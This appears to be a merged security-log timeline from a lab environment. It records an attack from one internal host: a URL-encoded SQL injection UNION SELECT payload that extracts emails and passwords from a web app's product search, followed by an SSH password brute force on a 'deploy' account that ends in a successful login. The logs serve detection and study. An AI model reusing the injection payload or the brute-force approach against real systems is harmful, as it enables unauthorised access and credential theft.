| 03:09:22 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:59978/6 (1536 bytes) | never seen in baseline |
| 03:09:22 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (425 bytes) | never seen in baseline |
| 03:09:22 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:59974/6 (634 bytes) | never seen in baseline |
| 03:09:41 | lab-data | auditd | lab-data/root | exec:curl | curl -s -H -d http://10.20.10.16:3000/rest/user/login | never seen in baseline |
| 03:09:41 | lab-data | auditd |  | exec:python3 | python3 -c | never seen in baseline |
| 03:09:41 | lab-app | zeek_conn |  | conn:http | 10.20.10.16:3000 sent=184B | never seen in baseline |
| 03:09:42 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:59978/6 (1536 bytes) | never seen in baseline |
| 03:09:42 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (431 bytes) | never seen in baseline |
| 03:09:42 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:59978/6 (1536 bytes) | never seen in baseline |
| 03:09:42 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (431 bytes) | never seen in baseline |
| 03:09:42 | lab-data | vpcflow |  | flow:ACCEPT ×2 | 10.20.20.138:59974/6 (634 bytes) | never seen in baseline |
| 03:09:42 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (425 bytes) | never seen in baseline |
| 03:09:42 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:59990/6 (1568 bytes) | never seen in baseline |
| 03:09:42 | lab-app | vpcflow |  | flow:ACCEPT ×2 | 10.20.10.16:3000/6 (431 bytes) | never seen in baseline |
| 03:09:42 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:59990/6 (1568 bytes) | never seen in baseline |
| 03:09:42 | lab-app | vpcflow |  | flow:ACCEPT ×2 | 10.20.10.16:3000/6 (431 bytes) | never seen in baseline |
| 03:09:53 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:59990/6 (1568 bytes) | never seen in baseline |
| 03:09:53 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (431 bytes) | never seen in baseline |
| 03:09:53 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:59990/6 (1568 bytes) | never seen in baseline |
| 03:10:01 | lab-app | web |  | http:GET ×2 | /rest/products/search?q=qwert%27%29%29+UNION+SELECT+id%2cemail%2cpassword%2c%274%27%2c%275%27%2c%276%27%2c%277%27%2c%278 | alert 31103 level 7; never seen in baseline |
| 03:10:01 | lab-data | auditd | lab-data/root | exec:curl | curl -s --get --data-urlencode http://10.20.10.16:3000/rest/products/search | never seen in baseline |
| 03:10:01 | lab-data | auditd |  | exec:python3 | python3 -c | never seen in baseline |
| 03:10:01 | lab-app | zeek_conn |  | conn:http | 10.20.10.16:3000 sent=224B | never seen in baseline |
| 03:10:12 | lab-app | vpcflow |  | flow:ACCEPT ×2 | 10.20.10.16:3000/6 (504 bytes) | never seen in baseline |
| 03:10:12 | lab-data | vpcflow |  | flow:ACCEPT ×2 | 10.20.20.138:47102/6 (1390 bytes) | never seen in baseline |
| 03:10:14 | lab-data | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:10:16 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (544 bytes) | never seen in baseline |
| 03:10:16 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:41580/6 (1724 bytes) | never seen in baseline |
| 03:10:16 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (504 bytes) | never seen in baseline |
| 03:10:16 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:47102/6 (1390 bytes) | never seen in baseline |
| 03:10:16 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (544 bytes) | never seen in baseline |
| 03:10:16 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:41580/6 (1724 bytes) | never seen in baseline |
| 03:10:16 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (504 bytes) | never seen in baseline |
| 03:10:16 | lab-data | vpcflow |  | flow:ACCEPT ×2 | 10.20.20.138:47102/6 (1390 bytes) | never seen in baseline |
| 03:10:53 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (544 bytes) | never seen in baseline |
| 03:10:53 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:39894/6 (2279 bytes) | never seen in baseline |
| 03:10:53 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (1715 bytes) | never seen in baseline |
| 03:10:53 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:41580/6 (1724 bytes) | never seen in baseline |
| 03:10:53 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (544 bytes) | never seen in baseline |
| 03:10:53 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:39894/6 (2279 bytes) | never seen in baseline |
| 03:10:53 | lab-app | vpcflow |  | flow:ACCEPT ×2 | 10.20.10.16:22/6 (1715 bytes) | never seen in baseline |
| 03:10:58 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:39894/6 (2279 bytes) | never seen in baseline |
| 03:10:58 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (1715 bytes) | never seen in baseline |
| 03:10:58 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:39894/6 (2279 bytes) | never seen in baseline |
| 03:11:02 | lab-app | auth | lab-app/deploy | pam:sshd:authentication_failure ×8 | Dec 17 03:11:02 ip-10-20-10-16 sshd[4505]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ru | rare alert 5503 level 5 |
| 03:11:02 | lab-app | zeek_conn |  | conn:tcp | 10.20.10.16:22 sent=1155B | never seen in baseline |
| 03:11:02 | lab-app | auditd | lab-app/root | exec:sshd ×3 | /usr/sbin/sshd -t | never seen in baseline |
| 03:11:02 | lab-app | auditd |  | audit_user_err:sshd" |  | never seen in baseline |
| 03:11:02 | lab-app | zeek_conn |  | conn:tcp ×4 | 10.20.10.16:22 sent=1355B | never seen in baseline |
| 03:11:02 | lab-app | auditd | lab-app/root | exec:sshd ×2 | sshd | never seen in baseline |
| 03:11:02 | lab-app | auditd |  | exec:/usr/sbin/sshd ×2 | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 03:11:02 | lab-app | auditd | lab-app/root | exec:sshd ×2 | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 03:11:02 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 03:11:04 | lab-app | auth | lab-app/deploy | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 39894 ssh2 | rare alert 5760 level 5 |
| 03:11:04 | lab-app | auditd |  | audit_user_login:sshd" ×4 |  | never seen in baseline |
| 03:11:04 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 03:11:06 | lab-app | auth | lab-app/deploy | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 39918 ssh2 | alert 5763 level 10 |
| 03:11:06 | lab-app | auditd |  | audit_user_login:sshd" ×4 |  | never seen in baseline |
| 03:11:06 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 03:11:09 | lab-app | auth | lab-app/deploy | ssh:failed ×5 | Failed password for deploy from 10.20.20.138 port 39894 ssh2 | rare alert 5760 level 5 |
| 03:11:09 | lab-app | auditd |  | audit_user_login:sshd" ×4 |  | never seen in baseline |
| 03:11:11 | lab-app | zeek_conn |  | conn:tcp ×4 | 10.20.10.16:22 sent=252B | never seen in baseline |
| 03:11:11 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 03:11:13 | lab-app | auth | lab-app/deploy | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 39932 ssh2 | rare alert 5760 level 5 |
| 03:11:13 | lab-app | auditd |  | audit_user_login:sshd" ×2 |  | never seen in baseline |
| 03:11:13 | lab-app | auditd | lab-app/root | exec:systemd-tmpfiles | systemd-tmpfiles --clean | seen 1x in 4h of baseline |
| 03:11:13 | lab-app | auditd |  | audit_user_login:sshd" ×2 |  | never seen in baseline |
| 03:11:15 | lab-data | auditd | lab-data/root | exec:systemd-tmpfiles | systemd-tmpfiles --clean | seen 1x in 4h of baseline |
| 03:11:15 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 03:11:16 | lab-app | vpcflow |  | flow:ACCEPT ×2 | 10.20.10.16:22/6 (2251 bytes) | never seen in baseline |
| 03:11:16 | lab-data | vpcflow |  | flow:ACCEPT ×2 | 10.20.20.138:39918/6 (3239 bytes) | never seen in baseline |
| 03:11:16 | lab-app | vpcflow |  | flow:ACCEPT ×2 | 10.20.10.16:22/6 (2251 bytes) | never seen in baseline |
| 03:11:16 | lab-data | vpcflow |  | flow:ACCEPT ×2 | 10.20.20.138:39918/6 (3239 bytes) | never seen in baseline |
| 03:11:17 | lab-app | auth | lab-app/deploy | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 39894 ssh2 | rare alert 5760 level 5 |
| 03:11:17 | lab-app | auditd |  | audit_user_login:sshd" ×4 |  | never seen in baseline |
| 03:11:17 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 03:11:19 | lab-app | auth | lab-app/deploy | ssh:failed ×2 | Failed password for deploy from 10.20.20.138 port 39894 ssh2 | rare alert 5760 level 5 |
| 03:11:19 | lab-app | auth | lab-app/deploy | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 39894 ssh2 [preauth] | alert 5758 level 8 |
| 03:11:19 | lab-app | auth | lab-app/deploy | ssh:failed ×2 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | alert 2502 level 10 |
| 03:11:19 | lab-app | auth | lab-app/deploy | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 39932 ssh2 [preauth] | alert 5758 level 8 |
| 03:11:19 | lab-app | auth | lab-app/deploy | ssh:failed ×3 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | alert 2502 level 10 |
| 03:11:19 | lab-app | auth | lab-app/deploy | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 39918 ssh2 [preauth] | alert 5758 level 8 |
| 03:11:19 | lab-app | auth |  | ssh:failed | Disconnecting authenticating user deploy 10.20.20.138 port 39918: Too many authentication failures [preauth] | rare alert 2501 level 5 |
| 03:11:19 | lab-app | auth | lab-app/deploy | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 39896 ssh2 [preauth] | alert 5758 level 8 |
| 03:11:19 | lab-app | auth | lab-app/deploy | ssh:failed ×4 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | alert 2502 level 10 |
| 03:11:19 | lab-app | auth | lab-app/deploy | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 39894 ssh2 [preauth] | alert 5758 level 8 |
| 03:11:19 | lab-app | auth | lab-app/deploy | ssh:failed ×2 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | alert 2502 level 10 |
| 03:11:19 | lab-app | auth | lab-app/deploy | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 39932 ssh2 [preauth] | alert 5758 level 8 |
| 03:11:19 | lab-app | auth | lab-app/deploy | ssh:failed ×3 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | alert 2502 level 10 |
| 03:11:19 | lab-app | auth | lab-app/deploy | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 39918 ssh2 [preauth] | alert 5758 level 8 |
| 03:11:19 | lab-app | auth |  | ssh:failed | Disconnecting authenticating user deploy 10.20.20.138 port 39918: Too many authentication failures [preauth] | rare alert 2501 level 5 |
| 03:11:19 | lab-app | auth | lab-app/deploy | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 39896 ssh2 [preauth] | alert 5758 level 8 |
| 03:11:19 | lab-app | auth | lab-app/deploy | ssh:failed ×4 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | alert 2502 level 10 |
| 03:11:19 | lab-app | auditd |  | audit_user_login:sshd" ×4 |  | never seen in baseline |
| 03:11:20 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2491 bytes) | never seen in baseline |
| 03:11:20 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:39932/6 (3239 bytes) | never seen in baseline |
| 03:11:20 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2491 bytes) | never seen in baseline |
| 03:11:20 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:39932/6 (3239 bytes) | never seen in baseline |
| 03:11:25 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:11:35 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:45534/6 (2747 bytes) | never seen in baseline |
| 03:11:35 | lab-app | vpcflow |  | flow:ACCEPT ×2 | 10.20.10.16:22/6 (2123 bytes) | never seen in baseline |
| 03:11:35 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:39896/6 (3239 bytes) | never seen in baseline |
| 03:11:35 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2499 bytes) | never seen in baseline |
| 03:11:35 | lab-data | vpcflow |  | flow:ACCEPT ×2 | 10.20.20.138:39918/6 (3239 bytes) | never seen in baseline |
| 03:11:35 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (1787 bytes) | never seen in baseline |
| 03:11:35 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:45534/6 (2747 bytes) | never seen in baseline |
| 03:11:35 | lab-app | vpcflow |  | flow:ACCEPT ×2 | 10.20.10.16:22/6 (2123 bytes) | never seen in baseline |
| 03:11:35 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:39896/6 (3239 bytes) | never seen in baseline |
| 03:11:35 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2499 bytes) | never seen in baseline |
| 03:11:35 | lab-data | vpcflow |  | flow:ACCEPT ×2 | 10.20.20.138:39918/6 (3239 bytes) | never seen in baseline |
| 03:11:35 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (1787 bytes) | never seen in baseline |
| 03:11:42 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeFlowLogs | ec2 | never seen in baseline |
| 03:11:43 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:GetCallerIdentity | sts | never seen in baseline |
| 03:11:43 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeLogStreams | logs | never seen in baseline |
| 03:11:43 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:GetLogEvents | logs | never seen in baseline |
| 03:11:43 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeLogStreams | logs | never seen in baseline |
| 03:11:44 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2351 bytes) | never seen in baseline |
| 03:11:44 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:45552/6 (3059 bytes) | never seen in baseline |
| 03:11:44 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2491 bytes) | never seen in baseline |
| 03:11:44 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:39896/6 (3239 bytes) | never seen in baseline |
| 03:11:44 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2351 bytes) | never seen in baseline |
| 03:11:44 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:45552/6 (3059 bytes) | never seen in baseline |
| 03:11:44 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2491 bytes) | never seen in baseline |
| 03:11:44 | lab-data | vpcflow |  | flow:ACCEPT ×3 | 10.20.20.138:39896/6 (3239 bytes) | never seen in baseline |
| 03:11:44 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (784 bytes) | never seen in baseline |
| 03:11:44 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:45540/6 (3059 bytes) | never seen in baseline |
| 03:11:44 | lab-app | vpcflow |  | flow:ACCEPT ×2 | 10.20.10.16:22/6 (1787 bytes) | never seen in baseline |
| 03:11:44 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:45534/6 (3059 bytes) | never seen in baseline |
| 03:11:44 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2351 bytes) | never seen in baseline |
| 03:11:44 | lab-data | vpcflow |  | flow:ACCEPT ×2 | 10.20.20.138:39894/6 (960 bytes) | never seen in baseline |
| 03:11:44 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (784 bytes) | never seen in baseline |
| 03:11:44 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:45540/6 (3059 bytes) | never seen in baseline |
| 03:11:44 | lab-app | vpcflow |  | flow:ACCEPT ×2 | 10.20.10.16:22/6 (1787 bytes) | never seen in baseline |
| 03:11:44 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:45534/6 (3059 bytes) | never seen in baseline |
| 03:11:44 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2351 bytes) | never seen in baseline |
| 03:11:49 | lab-app | auth | lab-app/deploy | pam:sshd:authentication_failure ×4 | Dec 17 03:11:49 ip-10-20-10-16 sshd[4521]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ru | alert 5551 level 10 |
| 03:11:49 | lab-app | auditd | lab-app/root | exec:sshd | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 03:11:49 | lab-app | zeek_conn |  | conn:tcp | 10.20.10.16:22 sent=1271B | never seen in baseline |
| 03:11:49 | lab-app | auditd | lab-app/root | exec:sshd | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 03:11:49 | lab-app | zeek_conn |  | conn:tcp ×3 | 10.20.10.16:22 sent=1271B | never seen in baseline |
| 03:11:49 | lab-app | auditd | lab-app/root | exec:sshd ×2 | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 03:11:49 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 03:11:51 | lab-app | auth | lab-app/deploy | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 45534 ssh2 | rare alert 5760 level 5 |
| 03:11:51 | lab-app | auditd |  | audit_user_login:sshd" ×4 |  | never seen in baseline |
| 03:11:51 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 03:11:53 | lab-app | auth | lab-app/deploy | ssh:failed ×3 | Failed password for deploy from 10.20.20.138 port 45534 ssh2 | rare alert 5760 level 5 |
| 03:11:53 | lab-app | auditd |  | audit_user_login:sshd" ×2 |  | never seen in baseline |
| 03:11:54 | lab-app | auth | lab-app/deploy | ssh:failed ×2 | Failed password for deploy from 10.20.20.138 port 45552 ssh2 | rare alert 5760 level 5 |
| 03:11:54 | lab-app | auditd |  | audit_user_login:sshd" ×2 |  | never seen in baseline |
| 03:11:55 | lab-app | zeek_conn |  | conn:tcp ×2 | 10.20.10.16:22 sent=252B | never seen in baseline |
| 03:11:55 | lab-app | auditd |  | audit_user_auth:sshd |  | never seen in baseline |
| 03:11:55 | lab-app | zeek_conn |  | conn:tcp ×2 | 10.20.10.16:22 sent=252B | never seen in baseline |
| 03:11:55 | lab-app | auditd |  | audit_user_auth:sshd ×3 |  | never seen in baseline |
| 03:11:57 | lab-app | auth | lab-app/deploy | ssh:failed ×5 | Failed password for deploy from 10.20.20.138 port 45534 ssh2 | rare alert 5760 level 5 |
| 03:11:57 | lab-app | auditd |  | audit_user_login:sshd" ×4 |  | never seen in baseline |
| 03:11:57 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 03:11:59 | lab-app | auth | lab-app/deploy | ssh:failed ×8 | Failed password for deploy from 10.20.20.138 port 45534 ssh2 | rare alert 5760 level 5 |
| 03:11:59 | lab-app | auditd |  | audit_user_login:sshd" ×4 |  | never seen in baseline |
| 03:12:00 | lab-app | auth | lab-app/deploy | ssh:accepted ×2 | Accepted password for deploy from 10.20.20.138 port 45538 ssh2 | alert 40112 level 12 |
| 03:12:00 | lab-app | auth | lab-app/deploy | pam:sshd:session_opened | Dec 17 03:12:00 ip-10-20-10-16 sshd[4520]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | rare alert 5501 level 3 |
| 03:12:00 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_opened | Dec 17 03:12:00 ip-10-20-10-16 (systemd)[4528]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | rare alert 5501 level 3 |
| 03:12:00 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 03:12:00 | lab-app | auditd |  | audit_user_acct:sshd |  | never seen in baseline |
| 03:12:00 | lab-app | auditd |  | audit_cred_acq:sshd |  | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir start 1001 | never seen in baseline |
| 03:12:00 | lab-app | auditd |  | audit_user_acct:systemd-executor |  | never seen in baseline |
| 03:12:00 | lab-app | auditd |  | audit_cred_acq:systemd-executor |  | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | audit_user_start:systemd-executor |  | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:systemd | /usr/lib/systemd/systemd --user | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:30-systemd-environment-d-generator | /usr/lib/systemd/user-environment-generators/30-systemd-environment-d-generator | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:systemd-xdg-autostart-generator | /usr/lib/systemd/user-generators/systemd-xdg-autostart-generator /run/user/1001/systemd/generator /run/user/1001/systemd | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:systemd-executor ×2 | /usr/lib/systemd/systemd-executor --deserialize 12 --log-level info --log-target auto | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl | never seen in baseline |
| 03:12:00 | lab-app | auditd |  | exec:/bin/systemctl | /bin/systemctl --user set-environment DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/1001/bus | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user set-environment GSM_SKIP_SSH_AGENT_WORKAROUND=true | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 29 --log-level info --log-target auto | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user set-environment SSH_AUTH_SOCK=/run/user/1001/gnupg/S.gpg-agent.ssh | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:dash | sh -c -- | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:env ×3 | /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-mot | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:run-parts | run-parts --lsbsysinit /etc/update-motd.d | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:env | env | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/00-header | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:uname ×3 | uname -o | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/10-help-text | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/landscape/landscape-sysinfo.cache -newermt | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:grep | grep -c ^processor /proc/cpuinfo | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:bc | bc | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:cut ×2 | cut | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:date | /bin/date | never seen in baseline |
| 03:12:00 | lab-app | auditd | lab-app/deploy | exec:python3.12 | /usr/bin/python3 /usr/bin/landscape-sysinfo | never seen in baseline |
| 03:12:01 | lab-app | auth | lab-app/deploy | pam:sshd:session_closed | Dec 17 03:12:01 ip-10-20-10-16 sshd[4520]: pam_unix(sshd:session): session closed for user deploy | rare alert 5502 level 3 |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:python3.12 ×3 | landscape-sysin | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:who | who -q | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:chmod | chmod 0644 /var/lib/landscape/landscape-sysinfo.cache | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/50-motd-news | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/85-fwupd | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/updates-available | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/updates-available -newermt | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:grep | grep -q -m 1 . | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/91-contract-ua-esm-status | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:cut | cut -f4 | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh -e /usr/lib/ubuntu-release-upgrader/release-upgrade-motd | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:python3.12 | /usr/bin/python3 /usr/lib/ubuntu-release-upgrader/check-new-release -q | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | /bin/sh /etc/update-motd.d/92-unattended-upgrades | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/hwe-eol -newermt | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/97-overlayroot | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:sort | sort -r | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | egrep | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:grep | grep -E overlayroot\|/media/root-ro\|/media/root-rw /proc/mounts | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-fsck-at-reboot | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:gawk | awk /proc/uptime | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:date ×2 | date -d +%s | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:mount | mount | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:grep | grep -v /dev/nbd | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:gawk | awk | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:dumpe2fs | dumpe2fs -h /dev/nvme0n1p1 | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:grep | grep | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:cut ×2 | cut -d: -f 2- | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:grep ×2 | grep | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:cut ×2 | cut -d( -f 1 | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:grep | grep | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:cut | cut -d: -f 2- | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:date | date -d +%s | never seen in baseline |
